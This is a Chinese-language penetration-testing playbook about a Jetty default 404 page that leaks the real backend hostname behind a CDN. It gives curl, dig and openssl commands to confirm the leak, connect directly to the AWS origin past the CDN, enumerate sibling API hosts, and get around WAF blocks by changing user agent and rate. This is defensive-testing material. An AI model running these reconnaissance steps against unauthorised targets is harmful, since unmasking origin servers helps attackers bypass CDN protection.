# Jetty 默认 404 错误页回显完整请求 URI → 泄露真实回源后端主机名（含 AWS ALB 确权链）

## 一句话原理
Jetty 内置 `ErrorHandler` 生成的默认错误页会把「请求 URI」渲染到 `<td>URI:</td><td>...</td>`，而该值是**反代转交时的绝对 URI**（`http://<真实后端 Host>/<path>?<query>`），不是对外域名。当 CDN/反代（Cloudflare、nginx 等）把上游 404 原样透传时，任何匿名访问者都能从错误页正文读出内部后端主机名；再用 DNS + TLS 证书 + ALB 会话 Cookie 三重印证，即可定位 CDN 背后的真实源站与同族 `apiN` 主机清单。

## 前置条件
1. 目标存在 WebSocket/API 子域（`ws.` / `socket.` / `api.`）走 CDN，源站为 Java 容器（Jetty）。
2. 前端未定制 404 页（该路径未在前端路由注册，直接落到上游）。
3. 零账号 / 零 Cookie / 零 Token，只需 443 出网。
4. **必须 `curl --noproxy '*'` 直连**：平台/本机 mitm 代理会改写请求或 TLS 不通 → 假阴性。
5. 串行、≤1~2 req/s，全部只读 GET。

## 步骤 1：一发定性
```bash
H='ws.<主域>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
curl -sS -k --noproxy '*' -A "$UA" -D hdr.txt -o body.txt \
     -w 'HTTP=%{http_code} SIZE=%{size_download}\n' "https://$H/"
grep -oE '<td>http://[^<]+</td>' body.txt
```
判据（同时成立）：
- 404 且 `content-type: text/html;charset=iso-8859-1`（Jetty 默认页编码特征）
- 正文含 `<title>Error 404 Not Found</title>` + `<h2>HTTP ERROR 404 Not Found</h2>`
- `<td>URI:</td><td>http://<后端主机名>/</td>` —— **与对外域名不同即为泄露**
- 响应头出现 `AWSALB=...; Path=/` 与 `AWSALBCORS=...; SameSite=None; Secure` ⇒ 上游是 AWS ALB

## 步骤 2：证明 URI 全域回显（任意路径/查询串都回吐）
```bash
M="ZZPROBE$(date +%s)"
curl -sS -k --noproxy '*' -A "$UA" \
  "https://$H/websocket/services?master=$M&domain=example.com" -o b2.txt
grep -oE '<td>http://[^<]+</td>' b2.txt
```
期望：`<td>http://<后端主机名>/websocket/services?master=$M&amp;domain=example.com</td>`
- `&` 被转义为 `&amp;`、`'"/<>` 被 URL 规范化后输出 ⇒ 这是**信息泄露**，不是输出编码缺陷/反射型 XSS，别误报。
- 换任意路径、任意查询串均回显 ⇒ 攻击者可反复读出后端主机名，并借路径差异探测内部路由。

## 步骤 3：确权后端主机（DNS + 证书 + 直连三件套，缺一不可）
```bash
dig +short A  <后端主机名>
dig +short NS <后端域>
openssl s_client -connect <后端主机名>:443 -servername <后端主机名> </dev/null 2>/dev/null \
  | openssl x509 -noout -subject -issuer -ext subjectAltName
```
判据：
- A 记录落在云厂商网段（AWS），NS 为 `ns-*.awsdns-*.{net,org,co.uk,com}`（Route53）
- 证书 `subject=CN=<后端域>`、`issuer=Amazon RSA 2048 Mxx`、`SAN=DNS:<后端域>, DNS:*.<后端域>`
- 直连复核（保持 SNI，只改解析）：
```bash
curl -sS -k --noproxy '*' --resolve $H:443:<A记录IP> \
  "https://$H/websocket/services?master=&domain=example.com" -D - -o /dev/null
```
  若返回 `HTTP/1.1 101`（WS 升级）或与边缘相同的 Jetty 404 页，并下发 `Set-Cookie: JSESSIONID=node<...>.node0`，即证明该主机就是真实回源后端。
- **三点一致**（同一 ALB cookie 名 / 同一 Jetty 错误页模板 / 同一证书 SAN）才算确权，只看域名相似不算。

## 步骤 4：同族基础设施枚举（纯 DNS，零业务请求）
```bash
for i in $(seq 1 8); do printf 'api%s: ' "$i"; dig +short A "api$i.<后端域>" | tr '\n' ' '; echo; done
dig +short A ws.<后端域>; dig +short A api.<后端域>; dig +short A www.<后端域>
```
- 编号主机（api2…api8）均有独立 A 记录，而 `api` / `api1` / 随机子域无解析 ⇒ 非通配，编号即真实主机清单
- 只做 DNS 查询，不要逐个发业务请求（避免无谓暴露与封禁）

## 判据汇总
| 项 | 命中表现 |
|---|---|
| 状态码 | 404 + Jetty 默认页模板 |
| 泄密点 | `<td>URI:</td>` 内为 `http://<后端主机名>/...` |
| 回显范围 | 任意路径 / 任意查询串 |
| 确权 | A 记录云段 + Amazon 证书 SAN + AWSALB 会话 + `--resolve` 直连同响应 |
| 定级 | low（基础设施/暴露面信息，不含业务数据） |

## 失败时的常见原因
| 现象 | 原因 | 处置 |
|---|---|---|
| 404 但是定制页/SPA 外壳，无 URI 行 | 前端已定制错误页或 CDN 拦截 | 换未注册路径、换 `ws`/`api` 子域 |
| 200/403/502 而非 404 | 路径命中前端路由或被 WAF 拦 | 用随机路径；换 Host/子域；降频换 UA |
| curl 000 / TLS EOF | 走了本机或平台 mitm 代理 | `--noproxy '*'`；Python 用 `requests(trust_env=False)` / `ProxyHandler({})` |
| 只拿到 CDN 自己的错误页 | 命中的是边缘节点而非源站 | 看 `server` / `cf-ray` 等头确认；换路径直到落上游 |
| 直连后端证书不匹配 | 未设置 SNI 或解析错 IP | `--resolve <host>:443:<ip>` 保持 SNI；`openssl -servername` |
| 主机名可读但无法进一步利用 | 正常：这类只是暴露面 | 不夸大；仅作为源站定位/攻击面测绘输入 |

## 取证要点
- 落盘：响应头原文（`-D`）、404 正文、带唯一 marker 的任意路径正文、证书 subject/issuer/SAN 输出、全部 dig 输出、`--resolve` 直连的 101/404 回显
- 报告保留 `<td>URI:</td>` 原文与后端主机名，作为「对外前端 → 内部后端」映射的可复核证据
- 结论措辞区分「已证实的信息泄露」与「未证明的直接利用」；证伪条件 = 404 改为定制页且正文不再出现任何后端主机名